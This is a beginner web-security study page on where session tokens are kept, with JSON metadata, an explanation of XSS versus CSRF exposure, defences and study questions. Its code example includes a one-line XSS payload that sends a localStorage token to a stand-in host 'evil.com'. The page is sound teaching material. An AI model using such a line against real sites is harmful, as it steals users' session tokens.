---
{
  "domain": "b5-web-technologies-and-web-security",
  "subject": "HTTP",
  "title": "Session storage",
  "difficulty": "beginner",
  "importance": "core",
  "tier": "full",
  "order": 140,
  "prerequisites": [],
  "subtopics": [],
  "alsoIn": [],
  "related": [
    "local-storage",
    "browser-storage-security",
    "cookies",
    "sessions",
    "session-management-vulnerabilities",
    "cross-site-scripting-xss"
  ],
  "written": true,
  "lastReviewed": "2026-12-05",
  "commands": [
    "curl"
  ],
  "tools": [
    "browser-devtools",
    "burp-suite"
  ],
  "roles": [
    "web-application-penetration-tester",
    "application-security-engineer",
    "penetration-tester",
    "secure-code-reviewer",
    "web-security-specialist"
  ],
  "references": [
    {
      "title": "OWASP: HTML5 Security Cheat Sheet",
      "url": "https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html",
      "kind": "standard"
    },
    {
      "title": "MDN: Web storage API",
      "url": "https://developer.mozilla.org/docs/Web/API/Web_Storage_API",
      "kind": "official"
    },
    {
      "title": "PortSwigger Web Security Academy: XSS labs",
      "url": "https://portswigger.net/web-security",
      "kind": "tutorial"
    }
  ],
  "depth": "deep"
}
---
## In plain words

Where a site keeps your session proof matters: in a cookie the browser sends automatically, or in `localStorage`/`sessionStorage` that JavaScript reads. Each place has different risks.

## Definition

Session storage here means the client-side locations used to hold session state or tokens: cookies, `localStorage`, `sessionStorage`, in-memory variables, and the server-side stores behind them.

## Why it matters

A token in `localStorage` is readable by any script on the page, so one XSS exposes it. A token in a cookie without `HttpOnly` has the same issue; with it, scripts cannot read it but CSRF becomes the question.

## Mental model

Where a secret lives decides who can read it. A cookie with `HttpOnly` is a locked box JavaScript can't open; `localStorage` is a shelf anyone's script running on the page can walk up to.

## Deep dive

The core trade-off is XSS exposure vs CSRF exposure. Script-readable storage (`localStorage`, `sessionStorage`, a JS variable) means a single XSS bug anywhere on the page can exfiltrate the token wholesale — the attacker doesn't need to ride a request, they just read the value and ship it to their own server. An `HttpOnly` cookie closes that specific door (scripts can't read it), but because the browser now attaches it automatically to every request to that origin, the new question becomes whether a forged cross-site request can trigger actions using it — which is what `SameSite` and CSRF tokens are for. Neither storage choice is inherently safe; each converts the same underlying risk (token could be misused by someone who isn't the user) into a different specific attack class.

## Core concepts

- **Cookies**: sent automatically; can be `HttpOnly`; CSRF-relevant.
- **localStorage**: persistent, script-readable, same-origin.
- **sessionStorage**: per-tab, cleared on close, script-readable.
- **In-memory**: not persisted, lost on reload.
- **Server-side stores**: databases or caches holding session data; protect and expire them.

## How it works

1. Decide how the client proves identity.
2. Choose storage with the threat in mind (XSS vs CSRF).
3. Set flags and scope.
4. Clear client and server state on logout.

## Worked example

In DevTools, open Application → Storage on a lab app. Note where the token lives. If it is in `localStorage`, any XSS equals account takeover; if it is an `HttpOnly` cookie, XSS can still act as the user in-page but cannot exfiltrate the token itself.

## Attack scenarios

XSS plus script-readable storage gives silent token theft; shared computers and long-lived `localStorage` leave tokens behind; sensitive data kept in storage is readable by browser extensions and other scripts.

## Where to learn (free resources)

Linked references below, the labs in this workspace, and your own lab environment.

## Defences

Prefer `HttpOnly; Secure; SameSite` cookies for session tokens, keep tokens short-lived, never store secrets in web storage, add CSP to limit XSS, and clear storage on logout.

## Whitebox: source to sink

```javascript
// Vulnerable: token kept where any script on the page can read it
localStorage.setItem('authToken', token);
// one XSS anywhere on the site: `fetch('https://evil.com/?t=' + localStorage.authToken)`

// Fixed: let the browser hold it where scripts cannot read it at all
// (set server-side via Set-Cookie: session=...; HttpOnly; Secure; SameSite=Lax)
// client code never touches the token directly
```

## Practise this (labs, in order)

1. **PortSwigger — XSS labs**, then check where a lab app stores its session proof via DevTools → Application: https://portswigger.net/web-security
2. **MDN: Web Storage API** to understand exactly what each storage type exposes: https://developer.mozilla.org/docs/Web/API/Web_Storage_API

## Chains

A reflected or stored XSS bug, paired with a token in `localStorage`, becomes silent full account takeover in one step — no CSRF needed, no cookie flags to bypass, just `localStorage.getItem()` from the injected script.

## Study real reports

**HackerOne Hacktivity**, search **"localStorage token"**, **"XSS account takeover"**: https://hackerone.com/hacktivity

## Interview questions

1. Why does `HttpOnly` not fully solve the token-storage problem?
2. If you find a token in `localStorage` during a test, what's the very next thing you check for?
3. Why is `sessionStorage` not meaningfully safer than `localStorage` against XSS?

## Revision questions

- Why is `localStorage` risky for tokens?
- What does `HttpOnly` stop and not stop?
